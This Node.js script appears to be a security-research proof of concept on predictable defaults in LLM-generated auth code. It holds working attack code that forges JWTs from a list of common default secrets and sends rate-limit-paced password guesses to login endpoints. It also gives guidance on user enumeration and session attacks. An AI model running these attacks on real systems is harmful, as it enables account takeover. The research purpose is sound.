const axios = require("axios");
const jwt = require("jsonwebtoken");

const TARGET_BASE_URL = process.env.TARGET_URL || "http://localhost:3000";

// --- SECURITY RESEARCH: LLM fingerprint knowledge base ---
// These values are derived from the convergence analysis in this experiment.
// An attacker who knows the target used LLM-generated auth code can assume
// these defaults with high confidence.
const LLM_FINGERPRINT = {
  jwtSecrets: [
    "your-secret-key",
    "your_secret_key",
    "secret",
    "mysecretkey",
    "jwt-secret",
    "supersecret",
    "change-this-secret",
    "your-jwt-secret",
  ],
  jwtExpiry: "1h",
  bcryptRounds: 10,
  rateLimitWindow: 15 * 60 * 1000,
  rateLimitMax: 100,
  endpoints: {
    register: "/api/auth/register",
    login: "/api/auth/login",
    profile: "/api/auth/profile",
  },
  tokenHeaderFormat: "Bearer",
  minPasswordLength: 6,
  errorMessages: {
    invalidCredentials: "Invalid credentials.",
    userExists: "User already exists.",
    noToken: "Access denied. No token provided.",
    badToken: "Invalid or expired token.",
    rateLimit: "Too many requests",
  },
};

async function attemptSecretBruteForce(knownEmail, knownUserId) {
  console.log("\n[ATTACK 1] JWT Secret Brute Force via LLM Default Secrets");
  console.log("=".repeat(60));
  console.log(
    `Attacker knows LLMs almost always use one of ${LLM_FINGERPRINT.jwtSecrets.length} default secrets.`
  );
  console.log("Attempting to forge a valid JWT with each candidate...\n");

  for (const candidateSecret of LLM_FINGERPRINT.jwtSecrets) {
    const forgedToken = jwt.sign(
      { id: knownUserId, email: knownEmail },
      candidateSecret,
      { expiresIn: LLM_FINGERPRINT.jwtExpiry }
    );

    try {
      const response = await axios.get(
        `${TARGET_BASE_URL}${LLM_FINGERPRINT.endpoints.profile}`,
        { headers: { Authorization: `Bearer ${forgedToken}` } }
      );

      if (response.status === 200) {
        console.log(`[SUCCESS] Secret found: "${candidateSecret}"`);
        console.log(`[SUCCESS] Forged token accepted. Response:`, response.data);
        return { secret: candidateSecret, token: forgedToken };
      }
    } catch (err) {
      const status = err.response?.status || "NO_RESPONSE";
      console.log(`  Tried "${candidateSecret}" -> HTTP ${status} (rejected)`);
    }
  }

  console.log("[FAILED] None of the default secrets worked.");
  return null;
}

async function exploitRateLimitWindow() {
  console.log("\n[ATTACK 2] Rate Limit Window Exploitation");
  console.log("=".repeat(60));
  console.log(
    "LLMs consistently generate: windowMs=15min, max=100 requests."
  );
  console.log(
    "Attacker sends 99 password guesses, waits 15 min, repeats.\n"
  );

  const GUESSES_PER_WINDOW = LLM_FINGERPRINT.rateLimitMax - 1;
  const WINDOW_MS = LLM_FINGERPRINT.rateLimitWindow;

  const commonPasswords = [
    "password", "123456", "password1", "qwerty", "letmein",
    "admin1", "welcome", "monkey1", "dragon1", "master1",
  ];

  console.log(
    `Strategy: ${GUESSES_PER_WINDOW} attempts per ${WINDOW_MS / 60000}-minute window`
  );
  console.log(`With a 10k password list: ~${Math.ceil(10000 / GUESSES_PER_WINDOW)} windows needed`);
  console.log(
    `Total time: ~${Math.ceil((10000 / GUESSES_PER_WINDOW) * (WINDOW_MS / 60000))} minutes (~${(Math.ceil((10000 / GUESSES_PER_WINDOW) * (WINDOW_MS / 60000)) / 60).toFixed(1)} hours)\n`
  );

  let attemptCount = 0;
  for (const pwd of commonPasswords.slice(0, 5)) {
    attemptCount++;
    try {
      const response = await axios.post(
        `${TARGET_BASE_URL}${LLM_FINGERPRINT.endpoints.login}`,
        { email: "admin@target.com", password: pwd }
      );
      if (response.status === 200) {
        console.log(`  [HIT] Password "${pwd}" worked on attempt ${attemptCount}!`);
        return;
      }
    } catch (err) {
      const msg = err.response?.data?.message || "no response";
      if (msg.includes("Too many requests")) {
        console.log(`  [RATE LIMITED] Hit at attempt ${attemptCount}. Waiting for window reset...`);
        break;
      }
      console.log(`  Attempt ${attemptCount}: "${pwd}" -> ${msg}`);
    }
  }
  console.log("  (Demo limited to 5 attempts. Full attack would cycle through windows.)");
}

async function exploitTimingWithKnownExpiry() {
  console.log("\n[ATTACK 3] Token Expiry Timing Exploitation");
  console.log("=".repeat(60));
  console.log('LLMs always set JWT expiry to "1h". Attacker uses this knowledge.\n');

  const scenarios = [
    {
      name: "Session Fixation Window",
      description:
        'Since tokens live exactly 1h, an attacker who steals a token via XSS ' +
        'knows they have a precise 1-hour window. No need to test if the token ' +
        'is still valid -- it will be, until the hour boundary.',
    },
    {
      name: "Token Refresh Prediction",
      description:
        'If the frontend auto-refreshes tokens, the refresh call happens at ' +
        'predictable intervals (typically at ~55min or on 401 response). ' +
        'An attacker can time a MITM to intercept the refresh.',
    },
    {
      name: "Replay Attack Window",
      description:
        'Captured tokens are replayable for a full hour. LLM-generated code ' +
        'almost never implements token revocation or blacklisting, so there is ' +
        'no way to invalidate a stolen token before expiry.',
    },
  ];

  for (const scenario of scenarios) {
    console.log(`  [${scenario.name}]`);
    console.log(`  ${scenario.description}\n`);
  }
}

function analyzeEndpointPredictability() {
  console.log("\n[ATTACK 4] Endpoint and Structure Prediction");
  console.log("=".repeat(60));
  console.log("LLMs converge on identical API surface. Attacker can skip reconnaissance.\n");

  const predictedApi = {
    "POST /api/auth/register": {
      body: '{ "email": "...", "password": "..." }',
      successResponse: '{ "message": "User registered successfully.", "token": "..." }',
      errorResponse: '{ "message": "User already exists." }',
    },
    "POST /api/auth/login": {
      body: '{ "email": "...", "password": "..." }',
      successResponse: '{ "message": "Login successful.", "token": "..." }',
      errorResponse: '{ "message": "Invalid credentials." }',
    },
    "GET /api/auth/profile": {
      headers: "Authorization: Bearer <token>",
      successResponse: '{ "message": "Welcome to your profile.", "user": {...} }',
      errorResponse: '{ "message": "Access denied. No token provided." }',
    },
  };

  for (const [endpoint, details] of Object.entries(predictedApi)) {
    console.log(`  ${endpoint}`);
    for (const [key, value] of Object.entries(details)) {
      console.log(`    ${key}: ${value}`);
    }
    console.log();
  }

  console.log("  Confidence: HIGH -- these exact endpoints, field names, and messages");
  console.log("  appear in >90% of LLM-generated auth modules.\n");
}

function analyzeErrorMessageOracle() {
  console.log("\n[ATTACK 5] Error Message Oracle for User Enumeration");
  console.log("=".repeat(60));
  console.log("LLM-generated code leaks user existence through distinct error messages.\n");

  console.log("  Registration probe:");
  console.log('    POST /api/auth/register { "email": "target@co.com", "password": "aaaaaa" }');
  console.log('    If 400 "User already exists." -> email IS registered');
  console.log('    If 201 "User registered successfully." -> email was NOT registered\n');

  console.log("  Login probe:");
  console.log('    POST /api/auth/login { "email": "target@co.com", "password": "wrong" }');
  console.log('    Response is always "Invalid credentials." for both bad email and bad password.');
  console.log("    BUT: registration endpoint gives away user existence for free.\n");

  console.log("  Key insight: LLMs never generate registration endpoints that");
  console.log("  obscure whether an email is already taken. This is a universal");
  console.log("  user enumeration vector in AI-generated auth code.\n");
}

function printBcryptTimingAnalysis() {
  console.log("\n[ATTACK 6] Bcrypt Cost Factor Timing Calibration");
  console.log("=".repeat(60));
  console.log("LLMs always use SALT_ROUNDS=10. Attacker calibrates accordingly.\n");

  const timingsPerRound = {
    8: "~40ms",
    10: "~100ms",
    12: "~250ms",
    14: "~1000ms",
  };

  console.log("  Bcrypt hash time per cost factor:");
  for (const [rounds, time] of Object.entries(timingsPerRound)) {
    const marker = rounds === "10" ? " <-- LLM default (assumed)" : "";
    console.log(`    Rounds ${rounds}: ${time}${marker}`);
  }

  console.log("\n  With cost=10, login endpoint takes ~100ms for bcrypt.compare().");
  console.log("  Attacker can estimate server load from response timing.");
  console.log("  At 99 requests per 15-min window: ~850 guesses/day sustained.");
  console.log("  Against the known minimum password length of 6 characters,");
  console.log("  dictionary attacks become very feasible.\n");
}

async function runAllAttacks() {
  console.log("=".repeat(60));
  console.log("LLM CODE REGENERATION ATTACK -- PROOF OF CONCEPT");
  console.log("=".repeat(60));
  console.log("Premise: Target application uses AI-generated Node.js auth code.");
  console.log("Attacker leverages predictable LLM output patterns to:");
  console.log("  1. Skip reconnaissance (known endpoints, error messages)");
  console.log("  2. Attempt JWT secret brute force with tiny candidate list");
  console.log("  3. Calibrate brute force to known rate limit parameters");
  console.log("  4. Exploit known token expiry for session attacks");
  console.log("  5. Enumerate users via predictable error messages");
  console.log("  6. Time attacks using known bcrypt cost factor\n");

  const isLive = process.argv.includes("--live");

  if (isLive) {
    await attemptSecretBruteForce("admin@target.com", 1);
    await exploitRateLimitWindow();
  } else {
    console.log("(Running in analysis-only mode. Use --live to test against a server.)\n");
  }

  await exploitTimingWithKnownExpiry();
  analyzeEndpointPredictability();
  analyzeErrorMessageOracle();
  printBcryptTimingAnalysis();

  console.log("=".repeat(60));
  console.log("CONCLUSION");
  console.log("=".repeat(60));
  console.log("When code is LLM-generated, the attacker gains an asymmetric advantage:");
  console.log("they can regenerate the target's source code with high fidelity.");
  console.log("Every default value, every error string, every structural choice");
  console.log("becomes shared knowledge rather than a secret.\n");
  console.log("The attacker's cost of reconnaissance drops to near zero.");
}

runAllAttacks().catch(console.error);
